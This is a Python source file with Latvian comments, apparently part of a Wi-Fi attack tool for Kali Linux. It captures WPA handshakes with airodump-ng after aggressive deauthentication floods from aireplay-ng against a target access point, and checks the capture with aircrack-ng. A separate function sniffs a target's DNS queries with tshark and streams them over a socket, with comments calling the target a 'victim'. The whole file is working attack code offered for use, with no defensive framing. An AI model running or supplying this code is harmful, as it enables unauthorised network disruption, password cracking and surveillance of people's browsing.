import subprocess
import os
import time

HACK_INTERFACE = "wlan1"


def run_cmd(cmd):
    try:
        return subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL).decode(
            'utf-8')
    except Exception as e:
        return str(e)


def deep_reset_card():
    """Restartē karti, lai novērstu RTL čipa sastingšanu."""
    run_cmd("sudo rfkill unblock wifi")
    run_cmd("sudo airmon-ng check kill")
    run_cmd(f"sudo ip link set {HACK_INTERFACE} down")
    run_cmd(f"sudo iw dev {HACK_INTERFACE} set type monitor")
    run_cmd(f"sudo ip link set {HACK_INTERFACE} up")


def start_sniffing(sock, target_ip):
    """Notver DNS pieprasījumus, lai redzētu, kur upuris sērfo."""
    # Šeit var izmantot tshark vai tcpdump
    cmd = f"sudo tshark -i eth0 -f 'udp port 53 and host {target_ip}' -T fields -e dns.qry.name"
    process = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    for line in iter(process.stdout.readline, ""):
        if line.strip():
            sock.sendall(f"[SNIFF] Upuris apmekle: {line.strip()}\n".encode())
def attack_wifi(target_data):
    bssid = target_data['bssid']
    chan = target_data['chan']
    ssid = target_data['ssid']

    # 1. Pilnīgs interfeisa restarts un kanāla fiksācija
    run_cmd(f"sudo airmon-ng check kill")
    run_cmd(f"sudo ip link set {HACK_INTERFACE} down")
    run_cmd(f"sudo iw dev {HACK_INTERFACE} set type monitor")
    run_cmd(f"sudo ip link set {HACK_INTERFACE} up")
    run_cmd(f"sudo iw dev {HACK_INTERFACE} set channel {chan}")  # Fiksējam kanālu šeit

    path = f"/home/kali/handshake_{bssid.replace(':', '')}"
    run_cmd(f"sudo rm -f {path}*")

    # 2. Sākam tveršanu
    dump_proc = subprocess.Popen(
        f"sudo airodump-ng -c {chan} --bssid {bssid} -w {path} --ignore-negative-one {HACK_INTERFACE}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )

    # 3. Uzlabotais Uzbrukums: 3 Viļņi
    # Vilnis 1: Īss, triecošs deauth (visiem klientiem)
    run_cmd(f"sudo timeout 5 aireplay-ng -0 5 -a {bssid} --ignore-negative-one {HACK_INTERFACE}")
    time.sleep(2)

    # Vilnis 2: Agresīvs flood režīms
    run_cmd(f"sudo timeout 10 aireplay-ng -0 0 -a {bssid} --ignore-negative-one {HACK_INTERFACE}")

    # Vilnis 3: Gaidīšanas fāze (lai klients paspēj nosūtīt handshake paketes)
    time.sleep(10)

    # 4. Pārbaude
    cap_file = f"{path}-01.cap"
    handshake_status = False
    if os.path.exists(cap_file):
        check_res = run_cmd(f"sudo aircrack-ng {cap_file}")
        if "1 handshake" in check_res:
            handshake_status = True

    dump_proc.terminate()
    run_cmd("sudo killall -9 airodump-ng aireplay-ng")

    if handshake_status:
        return True, f"[+++] NOTVERTS! {ssid} handshake saglabāts.", cap_file
    else:
        return False, f"[-] {ssid}: Handshake netika notverts. Mēģini vēlreiz.", None